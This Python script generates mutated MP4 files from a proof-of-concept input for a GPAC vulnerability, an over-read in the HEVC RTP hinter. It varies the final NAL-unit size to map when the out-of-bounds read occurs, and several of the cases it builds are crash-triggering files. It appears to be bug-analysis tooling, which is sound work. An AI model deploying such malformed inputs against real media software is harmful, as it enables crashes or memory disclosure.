#!/usr/bin/env python3
"""Generate HEVC-hint case files for gpac.cve-2022-29537 by mutating the PoC.

Usage: python3 hevchint_make_cases.py CRASH0 OUTDIR

CRASH0 is the dataset PoC (/testcase/crash.0), an MP4 with one hvc1 track,
12 samples of sizes [124,64,25,25,24,21,21,21,25,21,21,5], NAL length prefix
of 1 byte (hvcC lengthSizeMinusOne = 0).  The last sample (00 00 00 01 0a)
holds three ignored 0-byte NAL units and one 1-byte NAL unit at the end of
the sample buffer; the RTP hinter reads nalu[1] of that 1-byte unit, one
byte past the 5-byte sample allocation (gp_rtp_builder_do_hevc,
rtp_pck_mpeg4.c:594).

Each case keeps samples 1..11 unchanged and replaces sample 12 with a chosen
byte string, then fixes the mdat box size and the stsz entry for sample 12.
Samples 1..11 leave the builder with bytes already in the current RTP packet
(builder->bytesInPacket > 0), so the final NAL unit is handled on the
aggregation branch, as in the PoC.  Varying the final NAL unit's size is the
probe of the invariant "gp_rtp_builder_do_hevc reads nalu[1], so a NAL unit
reaching it must have at least 2 bytes available".

The NAL payload bytes are arbitrary (a plausible HEVC NAL header); only the
sizes and the end-of-buffer position matter for the over-read.
"""
import struct
import sys
from pathlib import Path

LAST_OFF = 432          # start of sample 12 in the PoC file
LAST_END = 437          # end of sample 12 / end of mdat payload
MDAT_SIZE_OFF = 32      # mdat box size field
MDAT_SIZE = 405
STSZ_ENTRY12 = 1215     # stsz entry for sample 12 (value 5) in the PoC file


def nal(size, fill=0x40):
    """One length-prefixed NAL unit (1-byte length prefix): [size][size bytes]."""
    body = bytes([fill, 0x01, 0x02, 0x03, 0x04, 0x05, 0x06, 0x07, 0x08, 0x09][:size])
    body = body + bytes(size - len(body)) if size > len(body) else body[:size]
    return bytes([size]) + body


def mutate(d, newlast):
    b = bytearray(d)
    assert len(b) == LAST_END + (len(d) - LAST_END)
    orig_last = bytes(b[LAST_OFF:LAST_END])
    assert orig_last == bytes.fromhex("000000010a"), orig_last.hex()
    b[LAST_OFF:LAST_END] = newlast
    delta = len(newlast) - (LAST_END - LAST_OFF)
    b[MDAT_SIZE_OFF:MDAT_SIZE_OFF + 4] = struct.pack(">I", MDAT_SIZE + delta)
    pos = STSZ_ENTRY12 + delta
    b[pos:pos + 4] = struct.pack(">I", len(newlast))
    return bytes(b)


def cases():
    # name -> sample-12 byte string
    return {
        # original PoC last sample: three ignored 0-byte NALs + 1-byte NAL at end
        "poc": bytes.fromhex("000000010a"),
        # single 0-byte NAL (ignored by the hinter, line 821): no unit reaches do_hevc
        "solo0": nal(0),
        # single 1-byte NAL at the end of the sample: nalu[1] over-reads
        "solo1": nal(1),
        # 1-byte NAL followed by a 2-byte NAL: nalu[1] of the 1-byte unit is the
        # next length prefix, in bounds; probes that the over-read needs the unit
        # to end the buffer
        "solo1mid": nal(1) + nal(2),
        # 2,3,5-byte final NAL units: nalu[0] and nalu[1] in bounds
        "solo2": nal(2),
        "solo3": nal(3),
        "solo5": nal(5),
        # a valid final sample: a copy of sample 1 (124 real NAL bytes),
        # so the whole file hints without error on both builds
        "valid": None,
        # aggregation-path family: three ignored 0-byte NAL units clear
        # accessUnitStartFlag so the final NAL unit is handled on the
        # aggregation branch (builder->bytesInPacket > 0, reading nalu[1]),
        # as in the PoC (h_orig).  The final NAL unit size is the only variable.
        "agg0": bytes([0, 0, 0]) + nal(0),   # four ignored 0-byte units, none reaches do_hevc
        "agg1": bytes([0, 0, 0]) + nal(1),   # 1-byte unit on the aggregation branch: nalu[1] over-reads
        "agg2": bytes([0, 0, 0]) + nal(2),   # 2-byte unit: nalu[0] and nalu[1] in bounds
        "agg3": bytes([0, 0, 0]) + nal(3),
        "agg5": bytes([0, 0, 0]) + nal(5),
    }


def main():
    crash0, outdir = Path(sys.argv[1]), Path(sys.argv[2])
    outdir.mkdir(parents=True, exist_ok=True)
    d = crash0.read_bytes()
    # sample 1 bytes for the valid case: chunk 1 begins at file offset 40, size 124
    sample1 = d[40:40 + 124]
    cs = cases()
    cs["valid"] = sample1
    for name, newlast in cs.items():
        out = mutate(d, newlast)
        (outdir / f"{name}.mp4").write_bytes(out)
        print(f"{name}\tlast_sample_len={len(newlast)}\tfile_len={len(out)}\t"
              f"last_hex={bytes(newlast)[:16].hex()}")


if __name__ == "__main__":
    main()
